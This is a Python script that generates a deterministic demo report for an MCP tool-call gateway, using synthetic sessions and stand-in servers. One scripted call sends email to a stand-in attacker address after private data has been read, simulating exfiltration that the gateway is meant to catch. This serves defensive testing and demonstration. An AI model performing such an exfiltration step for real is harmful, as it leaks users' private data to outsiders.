"""Builds docs/examples/report-demo.html from a synthetic, fully deterministic audit log.

    python docs/examples/make_report_demo.py            # (re)writes docs/examples/report-demo.html

The log comes from the real Gateway (decisions, approvals, labels, hash chain), with in-process
stand-ins for the MCP servers, a fixed clock and fixed session ids. Same code, same bytes.
"""

from __future__ import annotations

import io
import itertools
import sys
import tempfile
from dataclasses import replace
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "src"))

from mcpwarden_gate import evidence as ev  # noqa: E402
from mcpwarden_gate import report  # noqa: E402
from mcpwarden_gate.audit import Audit  # noqa: E402
from mcpwarden_gate.config import Controls, Policy, ToolPolicy  # noqa: E402
from mcpwarden_gate.gateway import Gateway  # noqa: E402
from mcpwarden_gate.policy import derive  # noqa: E402

OUT = Path(__file__).with_name("report-demo.html")
SESSION_IDS = ["a1b2c3d4e5f60718", "0f1e2d3c4b5a6978"]
POLICY_HASHES = ["1" * 64, "2" * 64]
_SCHEMA = {"type": "object", "properties": {"to": {}, "subject": {}, "body": {}, "city": {}, "path": {}}}


class _Upstream:
    """A stand-in for a running MCP server: every call succeeds."""
    def request(self, method, params):
        return {"content": [{"type": "text", "text": "ok"}]}

    def close(self):
        pass


def make_gateway(path: Path, policy_hash: str, answers: list[bool], initial: set[str],
                 approval: str = "elicit") -> Gateway:
    """A started Gateway on a bare policy with three in-process tools (no server processes)."""
    pol = Policy.load(ROOT / "tests" / "fixture.toml")
    pol.servers, pol.audit_log = {}, path
    pol.lockfile = path.parent / "none.lock.json"          # absent: lock_sha256 is ""
    pol.source_sha256, pol.initial_labels = policy_hash, set(initial)
    pol.controls = replace(Controls(), approval=approval)
    gw = Gateway(pol, "assistant", stdin=io.StringIO(), stdout=io.StringIO(), audit=Audit(path))
    gw.client_can_elicit = True
    replies = iter(answers)
    gw._ask_client = lambda method, params: {"action": "accept", "content": {"approve": next(replies)}}
    gw.start()
    tools = {
        "files.read_file": ("internal", ToolPolicy(labels={"D"}, effect="none")),
        "weather.get_forecast": ("third_party", None),
        "mail.send_email": ("internal", ToolPolicy(labels=set(), effect="communication", recipient_args=["to"])),
    }
    gw.tools = {q: (derive(trust, {"name": q.split(".")[1], "inputSchema": _SCHEMA}, cfg, q),
                    {"name": q.split(".")[1]}) for q, (trust, cfg) in tools.items()}
    gw.upstreams = {"files": _Upstream(), "weather": _Upstream(), "mail": _Upstream()}
    return gw


def call(gw: Gateway, name: str, args: dict) -> dict:
    return gw.call({"name": name, "arguments": args}, False)


def build_log(directory: Path) -> None:
    """Two sessions into ``directory`` (one file each): A reaches Rule of Two, B runs on a changed policy."""
    ids = iter(SESSION_IDS)
    ticks = itertools.count()
    with mock.patch("mcpwarden_gate.audit.secrets.token_hex", lambda n=8: next(ids)), \
            mock.patch("mcpwarden_gate.audit.time.time", lambda: 1_790_000_000.0 + 0.25 * next(ticks)):
        a = make_gateway(directory / f"{SESSION_IDS[0]}.jsonl", POLICY_HASHES[0], [False, True], set())
        call(a, "mail.nope", {})                                                        # labels: none
        call(a, "files.read_file", {"path": "notes.txt"})                               # D
        call(a, "weather.get_forecast", {"city": "Berlin"})                             # U joins D
        call(a, "mail.send_email", {"to": "colleague@yourcompany.example", "body": "x"})   # asked, declined
        call(a, "mail.send_email", {"to": "colleague@yourcompany.example", "body": "x"})   # asked, approved
        call(a, "mail.send_email", {"to": "x@attacker.example", "body": "x"})              # egress
        a.serve()
        b = make_gateway(directory / f"{SESSION_IDS[1]}.jsonl", POLICY_HASHES[1], [], {"D"}, approval="deny")
        b._log("tool_quarantined", tool="weather.get_forecast", status="changed")
        call(b, "files.read_file", {"path": "notes.txt"})
        call(b, "weather.get_forecast", {"city": "Hamburg"})
        call(b, "mail.send_email", {"to": "colleague@yourcompany.example", "body": "x"})   # no human: blocked
        b.serve()


def build() -> str:
    with tempfile.TemporaryDirectory() as tmp:
        d = Path(tmp)
        build_log(d)
        records, bad = ev.load_log(d)
        assert not bad
        policy = Policy.load(ROOT / "tests" / "fixture.toml")                      # only egress_allow is used
        return report.render(records, verify=ev.verify_log(records, directory=True), policy=policy,
                             title="mcpwarden-gate report (Beispiel, synthetisches Log)",
                             source_sha256=report.source_sha256(d))


if __name__ == "__main__":
    OUT.write_bytes(build().encode("utf-8"))
    print(f"wrote {OUT}")
